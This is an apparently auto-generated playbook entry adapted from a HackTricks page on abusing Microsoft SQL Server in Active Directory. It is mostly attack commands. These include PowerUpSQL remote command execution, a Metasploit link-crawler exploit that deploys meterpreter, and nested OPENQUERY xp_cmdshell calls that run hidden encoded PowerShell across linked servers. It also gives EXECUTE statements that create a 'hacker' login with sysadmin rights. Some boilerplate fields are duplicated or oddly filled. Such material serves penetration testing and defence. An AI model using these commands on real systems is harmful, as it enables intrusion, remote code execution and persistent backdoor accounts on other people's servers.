# MSSQL AD Abuse

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-82292CB598572F41`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/abusing-ad-mssql.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/abusing-ad-mssql.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

The powershell module PowerUpSQL is very useful in this case.

## Concept

The powershell module PowerUpSQL is very useful in this case.

## Objective

Reproduce the documented solution for MSSQL AD Abuse and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- MSSQL Enumeration / Discovery
- MSSQL RCE
- Metasploit
- Execute queries in trustable link

## Tools

file

## Phases

### recon: **MSSQL Enumeration / Discovery**

The powershell module PowerUpSQL is very useful in this case.

```bash
Import-Module .\PowerupSQL.psd1
```

### exploitation: MSSQL RCE

It might be also possible to execute commands inside the MSSQL host Check in the page mentioned in the following section how to do this manually.

```bash
Invoke-SQLOSCmd -Instance "srv.sub.domain.local,1433" -Command "whoami" -RawResults
# Invoke-SQLOSCmd automatically checks if xp_cmdshell is enable and enables it if necessary
```

### analysis: Metasploit

You can easily check for trusted links using metasploit. Notice that metasploit will try to abuse only the openquery() function in MSSQL (so, if you can't execute command with openquery() you will need to try the EXECUTE method manually to execute commands, see more below.)

**Expected:** #Set username, password, windows auth (if using AD), IP...
msf> use exploit/windows/mssql/mssql_linkcrawler
[msf> set DEPLOY true] #Set DEPLOY to true if you want to abuse the privileges to obtain a meterpreter session

### analysis: Execute queries in trustable link

Execute queries through the link (example: find more links in the new accessible instance): {% hint style="warning" %} Check where double and single quotes are used, it's important to use them that way. {% endhint %} You can continue these trusted links chain forever manually. If you cannot perform actions like exec xp_cmdshell from openquery() try with the EXECUTE method.

Documented artifact:
select * from openquery("dcorp-sql1", 'select * from master..sysservers')

### analysis: Execute queries in trustable link (command 2)

Execute queries through the link (example: find more links in the new accessible instance): {% hint style="warning" %} Check where double and single quotes are used, it's important to use them that way. {% endhint %} You can continue these trusted links chain forever manually. If you cannot perform actions like exec xp_cmdshell from openquery() try with the EXECUTE method.

Documented artifact:
# First level RCE
SELECT * FROM OPENQUERY("", 'select @@servername; exec xp_cmdshell ''powershell -w hidden -enc blah''')

# Second level RCE
SELECT * FROM OPENQUERY("", 'select * from openquery("", ''select @@servername; exec xp_cmdshell ''''powershell -enc blah'''''')')

### analysis: Manual - EXECUTE

You can also abuse trusted links using EXECUTE:

```bash
#Create user and give admin privileges
EXECUTE('EXECUTE(''CREATE LOGIN hacker WITH PASSWORD = ''''P@ssword123.'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
EXECUTE('EXECUTE(''sp_addsrvrolemember ''''hacker'''' , ''''sysadmin'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/abusing-ad-mssql.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/abusing-ad-mssql.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
